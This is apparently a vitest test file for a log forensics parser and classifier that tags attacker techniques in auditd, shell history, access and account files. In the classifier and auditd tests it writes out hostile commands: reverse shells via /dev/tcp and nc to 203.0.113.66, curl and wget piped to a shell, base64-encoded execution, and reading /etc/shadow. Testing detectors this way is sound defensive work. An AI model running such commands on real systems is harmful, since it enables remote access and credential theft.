import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import type { LogRecord } from '../src/core/types';
import { unwrap } from '../src/core/decompress';
import { baseName, pickParser } from '../src/parsers';
import { classifyCommand } from '../src/parsers/commands';
import { bruteForce, fmtTime, sessions } from '../src/views/analysis';

const fx = (n: string) => new Uint8Array(readFileSync(new URL(`./fixtures/${n}`, import.meta.url)));
const MTIME = Date.UTC(2024, 2, 5);

async function parse(name: string, as = name) {
  const { data } = await unwrap(fx(name));
  const fileName = baseName(as);
  const p = pickParser(data.subarray(0, 65536), fileName);
  const out: LogRecord[] = [];
  p.parse(data, { fileName, lastModified: MTIME, fileId: 0, year: 2024 }, (b) => out.push(...b));
  return { parser: p.id, records: out };
}
const ev = (rs: LogRecord[]) => rs.map((r) => r.fields.event);

describe('format detection', () => {
  it('routes each artifact to its parser, including syslog look-alikes', async () => {
    const want: [string, string][] = [
      ['audit.log', 'auditd'], ['access.log', 'access'], ['.bash_history', 'history'], ['.zsh_history', 'history'],
      ['fish_history', 'history'], ['dpkg.log', 'packages'], ['history.log', 'packages'], ['yum.log', 'packages'],
      ['dnf.rpm.log', 'packages'], ['passwd', 'accounts'], ['shadow', 'accounts'], ['group', 'accounts'], ['lastlog', 'lastlog'],
    ];
    for (const [f, p] of want) expect([f, (await parse(f)).parser]).toEqual([f, p]);
  });
  it('detects by content when the file was renamed', async () => {
    for (const [f, p] of [['audit.log', 'auditd'], ['dpkg.log', 'packages'], ['yum.log', 'packages'], ['access.log', 'access'],
      ['.zsh_history', 'history'], ['shadow', 'accounts'], ['passwd', 'accounts']]) {
      expect([f, (await parse(f, 'evidence-17.txt')).parser]).toEqual([f, p]);
    }
  });
});

describe('auditd', () => {
  it('parses raw + enriched records, nested msg and hex-encoded values', async () => {
    const { records: r } = await parse('audit.log');
    expect(r).toHaveLength(13);
    expect(r.every((x) => !x.fields.unparsed)).toBe(true);
    expect(ev(r)).toEqual(['auditd_start', 'auth_failure', 'auth_failure', 'audit_login', 'audit_rule_hit', 'exec', undefined, undefined,
      'sudo_command', 'user_created', 'audit_config_change', 'audit_anomaly', 'service_stop']);
    expect(r[1]).toMatchObject({ ts: 1709287200100, fields: { user: 'admin', src_ip: '198.51.100.23', res: 'failed', serial: 200 } });
    expect(r[3].fields).toMatchObject({ user: 'deploy', AUID: 'deploy', src_ip: '198.51.100.23' });
    expect(r[5].fields).toMatchObject({ command: 'bash -c bash -i >& /dev/tcp/203.0.113.66/4444 0>&1', technique: 'reverse_shell', serial: 300 });
    expect(r[7].fields.proctitle).toBe('bash -c bash -i');
    expect(r[8].fields).toMatchObject({ command: 'cat /etc/shadow', technique: 'credential_access' });
    expect(r[8].message).toBe('auid=1001 ran cat /etc/shadow on pts/1 (success)');
    expect(r[8].fields.user).toBe('auid=1001');
    // the new account's uid, not the uid of the process that created it
    expect(r[9].fields).toMatchObject({ user: 'backdoor', uid: 1337, actor_uid: 0 });
    expect(r[12]).toMatchObject({ host: 'web1', message: 'service stop auditd' });
  });
  it('feeds the brute-force view: failures then a success from the same IP', async () => {
    const [a] = bruteForce((await parse('audit.log')).records);
    expect(a).toMatchObject({ ip: '198.51.100.23', failures: 2 });
    expect(a.successes).toEqual([expect.objectContaining({ user: 'deploy' })]);
  });
  it('does not invent wtmp sessions from audit logins', async () => {
    expect(sessions((await parse('audit.log')).records).sessions).toHaveLength(0);
  });
});

describe('web access log', () => {
  it('parses combined, common and vhost lines with correct UTC time', async () => {
    const { records: r } = await parse('access.log');
    expect(r).toHaveLength(12);
    expect(r.every((x) => !x.fields.unparsed)).toBe(true);
    expect(r[0].fields).toMatchObject({ src_ip: '203.0.113.9', method: 'GET', path: '/', status: 200, bytes: 612 });
    expect(r[1].fields.user).toBe('bob');
    expect(r[2].ts).toBe(Date.parse('2024-03-01T10:00:02Z')); // +0200 offset applied
    expect(r[10]).toMatchObject({ host: 'www.example.com', fields: { vhost: 'www.example.com:443', src_ip: '192.0.2.14' } });
    expect(r[11].fields.status).toBe(304);
    expect(r[11].fields.bytes).toBeUndefined();
  });
  it('tags attack patterns and whether they were served', async () => {
    const { records: r } = await parse('access.log');
    expect(r.map((x) => x.fields.attack)).toEqual([undefined, undefined, 'sqli', 'traversal', 'sensitive_file', 'log4shell', 'xss',
      'malformed', 'admin_probe', 'scanner', undefined, undefined]);
    expect(r[4].fields.attack_status).toBe('served');
    expect(r[3].fields.attack_status).toBeUndefined();
  });
});

describe('shell history', () => {
  it('bash: HISTTIMEFORMAT stamps and technique tagging', async () => {
    const { records: r } = await parse('.bash_history');
    expect(r).toHaveLength(6);
    expect(r[0].ts).toBeUndefined();
    expect(r[1]).toMatchObject({ app: 'bash', ts: 1709287300000, message: 'whoami' });
    expect(r.map((x) => x.fields.technique)).toEqual([undefined, 'recon', 'download_exec', 'persistence', 'history_tamper', 'credential_access']);
  });
  it('zsh: extended history, durations and continuation lines', async () => {
    const { records: r } = await parse('.zsh_history');
    expect(r).toHaveLength(4);
    expect(r[1].fields).toMatchObject({ duration_s: 3, technique: 'download_exec' });
    expect(r[2].message).toBe('for i in 1 2; do \necho $i; done');
    expect(r[3].fields.event).toBe('cmd_history_tamper');
  });
  it('fish: cmd / when / paths', async () => {
    const { records: r } = await parse('fish_history');
    expect(r[1]).toMatchObject({ app: 'fish', ts: 1709287510000, fields: { technique: 'log_wipe', paths: '/var/log/auth.log' } });
  });
});

describe('package logs', () => {
  it('dpkg: install / upgrade / remove / purge with versions', async () => {
    const { records: r } = await parse('dpkg.log');
    expect(ev(r)).toEqual([undefined, 'pkg_install', undefined, undefined, 'pkg_upgrade', 'pkg_remove', 'pkg_purge']);
    expect(r[4].fields).toMatchObject({ package: 'openssh-server:amd64', old_version: '1:8.9p1-3', new_version: '1:8.9p1-3ubuntu0.6' });
  });
  it('apt history: one record per package, carrying command and requesting user', async () => {
    const { records: r } = await parse('history.log');
    expect(r.map((x) => `${x.fields.event} ${x.fields.package}`)).toEqual([
      'pkg_install nmap:amd64', 'pkg_install socat:amd64', 'pkg_install liblinear4:amd64', 'pkg_upgrade openssh-server:amd64', 'pkg_purge auditd:amd64']);
    expect(r[0]).toMatchObject({ ts: Date.parse('2024-03-01T10:05:00Z'), fields: { user: 'deploy', uid: 1001, command: 'apt install nmap socat' } });
    expect(r[2].fields.automatic).toBe(1);
    expect(r[3].fields).toMatchObject({ old_version: '1:8.9p1-3', new_version: '1:8.9p1-3ubuntu0.6' });
  });
  it('yum and dnf: user-set year and one record per upgrade', async () => {
    const y = (await parse('yum.log')).records;
    expect(ev(y)).toEqual(['pkg_install', 'pkg_upgrade', 'pkg_remove']);
    expect(fmtTime(y[0].ts)).toBe('2024-03-01 10:05:01');
    expect(ev((await parse('dnf.rpm.log')).records)).toEqual(['pkg_install', 'pkg_upgrade', 'pkg_remove']);
  });
});

describe('passwd / shadow / group', () => {
  it('flags UID 0 backdoors, inline hashes and system accounts with shells', async () => {
    const { records: r } = await parse('passwd');
    const flagged = Object.fromEntries(r.filter((x) => x.fields.event).map((x) => [x.fields.user, x.fields.event]));
    expect(flagged).toEqual({ 'www-data': 'system_account_shell', toor: 'uid0_account', backdoor: 'passwd_hash_inline' });
  });
  it('classifies shadow hashes without copying them into fields or message', async () => {
    const { records: r } = await parse('shadow');
    expect(r.map((x) => x.fields.hash)).toEqual(['yescrypt', 'locked', 'sha512', 'locked', 'empty', 'md5']);
    expect(ev(r)).toEqual(['password_set', undefined, 'password_set', undefined, 'empty_password', 'weak_password_hash']);
    expect(fmtTime(r[4].ts)).toBe('2024-03-01 00:00:00');
    for (const x of r) expect(x.message + JSON.stringify(x.fields)).not.toContain('$');
  });
  it('flags admin group membership and extra GID 0 groups', async () => {
    const { records: r } = await parse('group');
    expect(r.filter((x) => x.fields.event).map((x) => `${x.fields.group}:${x.fields.event}`)).toEqual([
      'adm:privileged_group', 'sudo:privileged_group', 'wheel0:gid0_group']);
  });
});

describe('lastlog', () => {
  it('reads the sparse per-UID array and skips never-logged-in UIDs', async () => {
    const { records: r } = await parse('lastlog');
    expect(r).toHaveLength(2);
    expect(r[1]).toMatchObject({ ts: Date.parse('2024-03-01T10:01:00Z'), fields: { uid: 1001, line: 'pts/1', src_ip: '198.51.100.23' } });
  });
});

describe('command classifier', () => {
  it('recognises techniques and leaves benign commands alone', () => {
    expect(classifyCommand('nc -e /bin/sh 203.0.113.66 4444')?.id).toBe('reverse_shell');
    expect(classifyCommand('echo Y3VybCBldmlsIHwgc2gK | base64 -d | sh')?.id).toBe('encoded_exec');
    expect(classifyCommand('systemctl stop auditd')?.id).toBe('defense_evasion');
    expect(classifyCommand('/usr/bin/curl -s http://203.0.113.66/x.sh | /bin/bash')?.id).toBe('download_exec');
    expect(classifyCommand('wget -qO- http://x/y | sudo /usr/bin/sh')?.id).toBe('download_exec');
    expect(classifyCommand('echo aGk= | base64 -d | /bin/sh')?.id).toBe('encoded_exec');
    expect(classifyCommand('curl -o bash.txt http://x/y')?.id).toBe('transfer');
    expect(classifyCommand('ls -la /home')).toBeUndefined();
    expect(classifyCommand('cat ~/.ssh/id_rsa.pub')).toBeUndefined();
  });
  it('tags sudo commands parsed from auth.log', async () => {
    const r = (await parse('auth.log')).records.find((x) => x.fields.event === 'sudo_command');
    expect(r?.fields.command).toBe('/usr/bin/apt update');
    expect(r?.fields.technique).toBeUndefined();
  });
});
